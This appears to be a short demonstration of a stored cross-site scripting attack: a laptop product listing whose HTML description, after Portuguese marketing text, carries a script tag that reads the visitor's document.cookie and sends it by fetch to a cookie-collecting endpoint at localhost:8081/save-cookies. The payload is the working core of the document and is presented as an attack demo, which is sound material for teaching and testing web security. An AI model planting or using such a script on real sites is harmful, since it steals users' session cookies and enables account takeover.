## Demo xss invasion

Description body: 

```html
<p>EXPERIÊNCIA IMERSIVA EM TELA FULL HD COM BORDAS MAIS FINAS EM 15.6” Os mais recentes processadores Intel® Core™ de 11ª geração oferecem uma capacidade de resposta incrível e permitem a realização de tarefas simultâneas de forma suave e contínua. Placa de vídeo integrada Intel® Iris Xe: oferece um grande avanço em jogos, streaming e criatividade, proporcionando uma experiência contínua ainda mais vívida e detalhada. Memória e armazenamento pensados para o dia a dia: alterne facilmente entre aplicativos abertos com 4 GB de memória. O SSD ainda proporciona maior tempo de bateria, rápida resposta e performance mais silenciosa. Experiência de visualização imersiva: tela Full HD de 15,6”, antirreflexo de alta definição com três lados de bordas finas, oferece uma imagem clara e brilhante que é agradável aos olhos com a solução de software ComfortView (reduz a emissão de luz azul). Utilize com conforto: uma dobradiça eleva o seu dispositivo a um ângulo ergonômico, o que proporciona uma experiência de digitação mais confortável. Mobilidade e design: fácil de levar com você para todos os lugares, o novo Inspiron 15 3000 ainda conta com uma bateria otimizada de 54Whr para ainda mais liberdade. Segurança e agilidade: otimize seu tempo com o leitor de impressão digital e faça orçamentos e outros cálculos em instantes com o teclado numérico. Tranquilidade incluída: Para você que valoriza a comodidade, a Dell oferece o serviço de Assistência Básica no Local por 12 meses (incluindo a garantia legal de 90 dias) em todo o território nacional. Realizamos diagnóstico remoto em horário comercial e, se for identificada a necessidade de substituição de algum componente, enviamos o nosso técnico onde você e seu equipamento estiverem. Para ficar ainda melhor, conte com 15 meses de McAfee MultiDevice, que permite que o cliente proteja mais 2 PCs, tablets ou smartphones, além da sua máquina Dell. Este modelo acompanha o sistema operacional Windows 11 para uma experiência completa e a versão do Microsoft 365 Personal que possui os aplicativos Premium do Office (Excel, PowerPoint, Word, OneDrive, entre outras aplicações) sem se preocupar em renovar a licença durante 1 ano. Os produtos baseados em assinatura Microsoft 365 devem ser ativados dentro de 6 meses (180 dias) a partir da data da fatura. Caso contrário, a ativação do produto falhará. Entre em contato diretamente com a Microsoft para obter assistência.</p>

<!-- xss script demo -->
<script>
// use this function to avoid shared variables
// on other script tags. (url will be only local)
(() => {
    const url = new URL('http://localhost:8081/save-cookies');
    url.searchParams.set('cookies', encodeURIComponent(document.cookie));
    fetch(url.toString());
})();
</script>
```

Price: 2699.99

Name: Notebook ACER 16GB i7 11a gen ssd 512gb
